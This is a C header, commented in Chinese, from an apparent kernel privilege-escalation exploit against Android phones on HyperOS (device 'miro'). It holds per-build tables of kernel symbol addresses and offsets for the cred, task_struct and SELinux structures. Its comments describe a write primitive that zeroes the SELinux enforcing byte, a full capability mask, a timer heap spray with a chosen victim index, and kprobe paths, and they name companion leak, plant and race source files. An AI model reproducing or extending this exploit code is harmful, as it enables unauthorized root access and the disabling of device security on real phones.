/*
 * miro_profile.h -- 每 build 一份的内核常量，运行期按 uname 选
 *
 * 为什么要有这张表
 * ----------------
 * 同一个机型（miro）换一次 OTA，`uname -r` 里的构建号就变，而
 * 【所有链接期符号地址全部作废】。哪怕上游版本、KMI、页大小都没变，
 * vmlinux 重新链接一次，符号位置就会整体挪动 ——
 * 4.0.3.0 这次实测：20 个符号里 5 个变了，位移从 -0x28 到 +0x1640，
 * 而且是非均匀的（不能用一个统一偏移糊过去）。
 *
 * 猜错的后果不是“跑不通”，而是【拿错的内核地址去写内核内存】：
 * 轻则写坏无关对象，重则 rb_erase 拿垃圾做旋转 → panic。
 * 所以这里的策略是 fail-closed：
 *   - uname 匹配不上任何一条 → 直接拒绝运行，不猜；
 *   - 页大小与 profile 不符 → 直接拒绝（4K 的几何跑 16K 内核必错）；
 *   - 提供的 override 名字也不存在 → 拒绝。
 *
 * 怎么加一个新 build
 * ------------------
 *   1) ./derive_profile.py vmlinux.elf --btf vmlinux.btf
 *   2) 把输出的 #define 抄进 src/profile.c 的新条目
 *   3) 设备上跑 khleak profile 确认选中了正确的一条
 *
 * 状态标记（沿用旧文件的约定）
 *   [V] 用 nm/objdump 对这份 Image 直接核过
 *   [B] 用目标自身 BTF 核过
 *   [M] 真机实测
 *   [C] 由已知量算术推导，且通过一致性校验
 */

#ifndef MIRO_PROFILE_H
#define MIRO_PROFILE_H

#include <stdint.h>

/* ------------------------------------------------------------------ 表结构 */

struct kh_links {
	uint64_t image_base;		/* _text */
	uint64_t stext;			/* _stext */

	/* slide 锚点。runtime = link + slide */
	uint64_t getpid;		/* __arm64_sys_getpid   [V] */
	uint64_t gettid;		/* __arm64_sys_gettid   [V] */
	uint64_t getppid;		/* __arm64_sys_getppid  [V] */
	uint64_t set_task_comm;		/* __set_task_comm      [V] */

	/* 三个分配点（kprobe 按名字挂，地址只用于打印/自检） */
	uint64_t do_timer_create;	/* [V] */
	uint64_t copy_process;		/* [V] */
	uint64_t prepare_creds;		/* [V] */
	uint64_t commit_creds;		/* [V] */

	/*
	 * 三个 _RET_IP_（已含函数内偏移）。
	 * 【不是】函数地址 + 固定值：偏移随构建变，必须跟着抄。
	 */
	uint64_t timer_link;		/* do_timer_create  + off */
	uint64_t task_alloc_link;	/* copy_process     + off */
	uint64_t cred_link;		/* prepare_creds    + off */

	/* 数据符号（kallsyms 给的是变量自身地址，不是它的值） */
	uint64_t selinux_state;		/* [V] */
	uint64_t user_ns;		/* init_user_ns       [V] */
	uint64_t root_user;		/* [V] */
	uint64_t init_groups;		/* [V] */
	uint64_t init_ucounts;		/* [V] */
	uint64_t init_task;		/* [V] */
	uint64_t init_cred;		/* [V] */
	uint64_t posix_timers_cache;	/* [V] */
	uint64_t memstart_addr;		/* [V] 变量地址，值见 linear_base */
	uint64_t kimage_voffset;	/* [V] */
};

struct kh_layout {
	/* 页与 CPU */
	uint32_t page_size;		/* 必须是 4096；16K 时几何整体不同 */
	uint32_t online_cpus;		/* 仅用于打印/自检上限 */

	/* k_itimer（[B] BTF） */
	uint32_t kitimer_bytes;
	uint32_t kitimer_node;		/* offsetof(it.cpu.node) */

	/* slab（[M] /proc/slabinfo，只能真机取） */
	uint32_t kitimer_slab_objs;
	uint32_t kitimer_slab_order;	/* pagesperslab = 1<<order */
	uint32_t task_slab_objs;
	uint32_t task_slab_order;
	uint32_t cred_slab_objsize;
	uint32_t cred_slab_objs;
	uint32_t cred_slab_order;

	/* task_struct（[B] BTF） */
	uint32_t task_struct_bytes;
	uint32_t task_cred;
	uint32_t task_real_cred;
	uint32_t task_comm;
	uint32_t task_tasks;
	uint32_t task_pid;
	uint32_t task_tgid;
	uint32_t task_sighand;

	/* cred（[B] BTF） */
	uint32_t cred_bytes;
	uint32_t cred_usage;
	uint32_t cred_uid;
	uint32_t cred_securebits;
	uint32_t cred_cap_inh;
	uint32_t cred_cap_perm;
	uint32_t cred_cap_eff;
	uint32_t cred_cap_bset;
	uint32_t cred_cap_amb;
	uint32_t cred_security;
	uint32_t cred_user;
	uint32_t cred_user_ns;
	uint32_t cred_ucounts;
	uint32_t cred_group_info;

	/* SELinux */
	uint32_t selinux_enforcing_off;

	/* 物理布局 */
	uint64_t linear_base;		/* PAGE_OFFSET - memstart_addr 的【值】 */
	uint64_t page_offset;
	uint64_t page_end;
	uint64_t phys_offset;
	uint32_t pa_bits;
};

struct kh_profile {
	const char *name;	/* 人读的名字（HyperOS 版本） */
	const char *match;	/* uname -r 里唯一的子串（构建号） */
	const char *release;	/* 完整 uname -r，只用于打印 */
	struct kh_links link;
	struct kh_layout lay;
};

/* ------------------------------------------------------------------ 选择器 */

/*
 * 当前生效的 profile。定义在 src/profile.c，由 kh_profile_init() 设置。
 *
 * 【不要】把它初始化成表里第一条：那样“匹配不到”会静默退化成
 * “用第一份地址”，正是这层要防的事。init 成功之前它指向一条
 * poison 条目（所有地址为 0），任何提前使用都会立刻暴露。
 */
extern const struct kh_profile *g_kh;

/*
 * 按 uname -r 选 profile。force 非 NULL 时只看 match 是否等于它
 * （调试用，页大小与自检仍然执行）。
 *
 * 返回 0 = 选中；负 = 拒绝（-ENOENT 不认识的构建，-EINVAL 页大小/自检不符）。
 */
int kh_profile_init(const char *force);

/* 打印当前 profile 与全部已知构建（`khleak profile` 用） */
void kh_profile_dump(void);

/* 1 = 已选中；0 = 还没 init（此时所有 MIRO_* 都是 0） */
int kh_profile_ready(void);
/* ------------------------------------------------------------------ 宏别名 */

/*
 * 下面这一段刻意保留【所有旧的宏名】。
 *
 * 目的：leak.c / plant.c / main.c / race.c 一行都不用改。
 * 值从“编译期常量”变成“运行期读结构体字段”，语义不变。
 *
 * 代价：不能再出现在静态初始化器和 _Static_assert 里。
 * 这类位置编译器会直接报错（“不是常量表达式”），不会静默算错 ——
 * 那正是我们想要的失败方式。
 */

#define MIRO_KERNEL_RELEASE	(g_kh->release)
#define MIRO_PAGE_SIZE		(g_kh->lay.page_size)
#define MIRO_ONLINE_CPUS	(g_kh->lay.online_cpus)

#define MIRO_LINK_IMAGE_BASE	(g_kh->link.image_base)
#define MIRO_LINK_STEXT		(g_kh->link.stext)
#define MIRO_LINK_GETPID	(g_kh->link.getpid)
#define MIRO_LINK_GETTID	(g_kh->link.gettid)
#define MIRO_LINK_GETPPID	(g_kh->link.getppid)
#define MIRO_LINK_SET_TASK_COMM	(g_kh->link.set_task_comm)
#define MIRO_LINK_DO_TIMER_CREATE (g_kh->link.do_timer_create)
#define MIRO_LINK_COPY_PROCESS	(g_kh->link.copy_process)
#define MIRO_LINK_PREPARE_CREDS	(g_kh->link.prepare_creds)
#define MIRO_LINK_COMMIT_CREDS	(g_kh->link.commit_creds)

#define MIRO_LINK_TIMER		(g_kh->link.timer_link)
#define MIRO_LINK_TASK_ALLOC	(g_kh->link.task_alloc_link)
#define MIRO_LINK_CRED		(g_kh->link.cred_link)

/* 函数内偏移，用于打印“do_timer_create+0xa8”这种可读形式 */
#define MIRO_OFF_TIMER_LINK \
	((uint32_t)(g_kh->link.timer_link - g_kh->link.do_timer_create))
#define MIRO_OFF_TASK_ALLOC \
	((uint32_t)(g_kh->link.task_alloc_link - g_kh->link.copy_process))
#define MIRO_OFF_CRED_LINK \
	((uint32_t)(g_kh->link.cred_link - g_kh->link.prepare_creds))

#define MIRO_LINK_SELINUX_STATE	  (g_kh->link.selinux_state)
#define MIRO_LINK_USER_NS	  (g_kh->link.user_ns)
#define MIRO_LINK_ROOT_USER	  (g_kh->link.root_user)
#define MIRO_LINK_GROUPS	  (g_kh->link.init_groups)
#define MIRO_LINK_UCOUNTS	  (g_kh->link.init_ucounts)
#define MIRO_LINK_INIT_TASK	  (g_kh->link.init_task)
#define MIRO_LINK_INIT_CRED	  (g_kh->link.init_cred)
#define MIRO_LINK_POSIX_TIMERS_CACHE (g_kh->link.posix_timers_cache)
#define MIRO_LINK_MEMSTART_ADDR	  (g_kh->link.memstart_addr)
#define MIRO_LINK_KIMAGE_VOFFSET  (g_kh->link.kimage_voffset)

/* k_itimer */
#define MIRO_KITIMER_BYTES	(g_kh->lay.kitimer_bytes)
#define MIRO_KITIMER_NODE	(g_kh->lay.kitimer_node)

/*
 * struct cpu_timer 里 node 之后的两个字段，del 探针要读它们：
 *   node+0   timerqueue_node node   （24B rb_node + 8B expires = 32B）
 *   node+32  timerqueue_head *head
 *   node+40  struct pid *it_pid     （代码里叫 tpid）
 *
 * 这两个是【相对 node 的固定差值】。旧代码里写死 0x98 / 0xa0，
 * 等于把 0x78 也一起写死了；换成从 node 推，至少把错地方缩到一处。
 */
#define MIRO_KITIMER_HEAD	(MIRO_KITIMER_NODE + 32)
#define MIRO_KITIMER_IT_PID	(MIRO_KITIMER_NODE + 40)

/* slab 尺寸由 page_size 与 order 推出，不要写死 8192 */
#define MIRO_KITIMER_SLAB_ORDER	(g_kh->lay.kitimer_slab_order)
#define MIRO_KITIMER_SLAB_OBJS	(g_kh->lay.kitimer_slab_objs)
#define MIRO_KITIMER_SLAB_SIZE \
	((uint32_t)((uint32_t)g_kh->lay.page_size << g_kh->lay.kitimer_slab_order))

#define MIRO_TASK_SLAB_ORDER	(g_kh->lay.task_slab_order)
#define MIRO_TASK_SLAB_OBJS	(g_kh->lay.task_slab_objs)
#define MIRO_TASK_SLAB_SIZE \
	((uint32_t)((uint32_t)g_kh->lay.page_size << g_kh->lay.task_slab_order))

/* cred_jar 的 objsize 与 sizeof(struct cred) 不是一个数，别混用 */
#define MIRO_CRED_SLAB_OBJSIZE	(g_kh->lay.cred_slab_objsize)
#define MIRO_CRED_SLAB_OBJS	(g_kh->lay.cred_slab_objs)
#define MIRO_CRED_SLAB_ORDER	(g_kh->lay.cred_slab_order)

/* task_struct */
#define MIRO_TASK_STRUCT_SIZE	(g_kh->lay.task_struct_bytes)
#define MIRO_TASK_CRED		(g_kh->lay.task_cred)
#define MIRO_TASK_REAL_CRED	(g_kh->lay.task_real_cred)
#define MIRO_TASK_COMM		(g_kh->lay.task_comm)
#define MIRO_TASK_TASKS		(g_kh->lay.task_tasks)
#define MIRO_TASK_PID		(g_kh->lay.task_pid)
#define MIRO_TASK_TGID		(g_kh->lay.task_tgid)
#define MIRO_TASK_SIGHAND	(g_kh->lay.task_sighand)

/* cred */
#define MIRO_CRED_BYTES		(g_kh->lay.cred_bytes)
#define MIRO_CRED_USAGE		(g_kh->lay.cred_usage)
#define MIRO_CRED_UID		(g_kh->lay.cred_uid)
#define MIRO_CRED_SECUREBITS	(g_kh->lay.cred_securebits)
#define MIRO_CRED_CAP_INH	(g_kh->lay.cred_cap_inh)
#define MIRO_CRED_CAP_PERM	(g_kh->lay.cred_cap_perm)
#define MIRO_CRED_CAP_EFF	(g_kh->lay.cred_cap_eff)
#define MIRO_CRED_CAP_BSET	(g_kh->lay.cred_cap_bset)
#define MIRO_CRED_CAP_AMB	(g_kh->lay.cred_cap_amb)
#define MIRO_CRED_SECURITY	(g_kh->lay.cred_security)
#define MIRO_CRED_USER		(g_kh->lay.cred_user)
#define MIRO_CRED_USER_NS	(g_kh->lay.cred_user_ns)
#define MIRO_CRED_UCOUNTS	(g_kh->lay.cred_ucounts)
#define MIRO_CRED_GROUP_INFO	(g_kh->lay.cred_group_info)

/* SELinux：enforcing 在 selinux_state 里的相对偏移（4K/6.6 上恒为 0） */
#define MIRO_SELINUX_ENFORCING_OFF (g_kh->lay.selinux_enforcing_off)

/*
 * 零写落点：rb_erase 的 8 字节零写对准 enforcing 字节。
 * 这个 -7 是“写原语的像素偏移”，不随 build 变 —— 变的是
 * enforcing 在结构体里的偏移，那个走 MIRO_SELINUX_ENFORCING_OFF。
 */
#define MIRO_SELINUX_WRITE_BIAS	((uint64_t)(int64_t)-7)

/* 物理布局 */
#define MIRO_LINEAR_BASE	(g_kh->lay.linear_base)
#define MIRO_PAGE_OFFSET	(g_kh->lay.page_offset)
#define MIRO_PAGE_END		(g_kh->lay.page_end)
#define MIRO_PHYS_OFFSET	(g_kh->lay.phys_offset)
#define MIRO_PA_BITS		(g_kh->lay.pa_bits)
#define MIRO_MAX_PFN \
	((UINT64_C(1) << (g_kh->lay.pa_bits - 12)) - 1)

#define MIRO_OBJECT_PFN(kva) \
	((((kva) & ~(uint64_t)(g_kh->lay.page_size - 1)) - \
	  g_kh->lay.linear_base) >> 12)

/* ------------------------------------------------------------------ 不随构建变的常量 */

/*
 * 下面这些与 vmlinux 无关（是行为参数或协议常量），
 * 保持字面量：改动它们等于改利用策略，不该跟着 profile 走。
 */
#define MIRO_NTIMERS		2048	/* 参考实现 */
#define MIRO_TIMER_INDEX	1024	/* 第 1024 个当 victim */
#define MIRO_CARRIER_LEN	8192U	/* socket 载体写入字节 */

#define MIRO_FULLCAP		0x1ffffffffffULL

/* tracefs 路径：由 DAC/SELinux 决定，不由内核构建决定 */
#define MIRO_TRACE_ROOT		"/sys/kernel/tracing"
#define MIRO_EV_TRIGGER		MIRO_TRACE_ROOT "/events/kmem/rss_stat/trigger"
#define MIRO_EV_RSS_ENABLE	MIRO_TRACE_ROOT "/events/kmem/rss_stat/enable"
#define MIRO_KPROBE_EVENTS	MIRO_TRACE_ROOT "/kprobe_events"

/* 旧代码里可能残留的占位符；保留以免外部脚本引用时编译不过 */
#define MIRO_TODO 0xdeadbeefdeadbeefULL
#define MIRO_ASSERT_DERIVED(name) /* 编译期校验已移到 kh_profile_init() */

#endif /* MIRO_PROFILE_H */
